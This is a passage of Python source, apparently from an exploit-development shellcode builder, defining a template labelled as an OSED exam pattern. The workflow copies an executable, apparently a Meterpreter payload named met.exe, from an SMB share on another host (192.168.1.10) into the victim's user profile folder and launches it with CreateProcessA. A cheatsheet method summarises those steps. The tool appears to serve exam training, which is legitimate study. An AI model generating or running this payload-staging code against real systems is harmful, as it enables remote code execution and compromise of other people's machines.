                    "copy_ret",
                    SuccessPredicate.NONZERO,
                    true_block="run_payload",
                    false_block="fail",
                ),
            )),
            Block("run_payload", (
                AllocateStruct("si", "STARTUPINFOA"),
                AllocateStruct("pi", "PROCESS_INFORMATION"),
                ZeroStruct("si"),
                WriteStructField("si", "cb", Immediate(0x44)),
                ZeroStruct("pi"),
                CallAPI(
                    "CreateProcessA",
                    arguments=(
                        Immediate(0),               # lpApplicationName = NULL
                        AddressOf("dest_path_buf"),  # lpCommandLine
                        Immediate(0),               # lpProcessAttributes = NULL
                        Immediate(0),               # lpThreadAttributes = NULL
                        Immediate(0),               # bInheritHandles = FALSE
                        Immediate(0),               # dwCreationFlags = 0
                        Immediate(0),               # lpEnvironment = NULL
                        Immediate(0),               # lpCurrentDirectory = NULL
                        AddressOf("si"),            # lpStartupInfo
                        AddressOf("pi"),            # lpProcessInformation
                    ),
                    result="cpa_ret",
                ),
                Compare(
                    "cpa_ret",
                    SuccessPredicate.NONZERO,
                    true_block="success",
                    false_block="fail",
                ),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRCopyUserprofileExecTemplate(WorkflowTemplate):
    """IR-backed copy_userprofile_exec template (OSED exam pattern).

    GetUserNameA + lstrcatA + CopyFileExA + CreateProcessA + TerminateProcess.
    """

    def __init__(self) -> None:
        super().__init__(build_copy_userprofile_exec_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        exit_str = config.exit_strategy
        if exit_str == "exit_process":
            exit_str = "terminate_process"
        strategy = _parse_exit_strategy(exit_str)
        return build_copy_userprofile_exec_workflow(
            src_path=config.src_path or r"\\192.168.1.10\share\met.exe",
            path_prefix=config.path_prefix or r"C:\Users" + "\\",
            path_suffix=config.path_suffix or r"\met.exe",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        src = config.src_path or r"\\192.168.1.10\share\met.exe"
        prefix = config.path_prefix or r"C:\Users" + "\\"
        suffix = config.path_suffix or r"\met.exe"
        return [
            ("SMB source path", src),
            ("Destination pattern", f"{prefix}<username>{suffix}"),
            ("Uses GetUserNameA (advapi32.dll)", ""),
            ("Uses CopyFileExA (6 args)", ""),
            ("Uses CreateProcessA (10 args, STARTUPINFOA/PROCESS_INFORMATION)", ""),
            ("Exit: TerminateProcess(-1, 0)", ""),
        ]
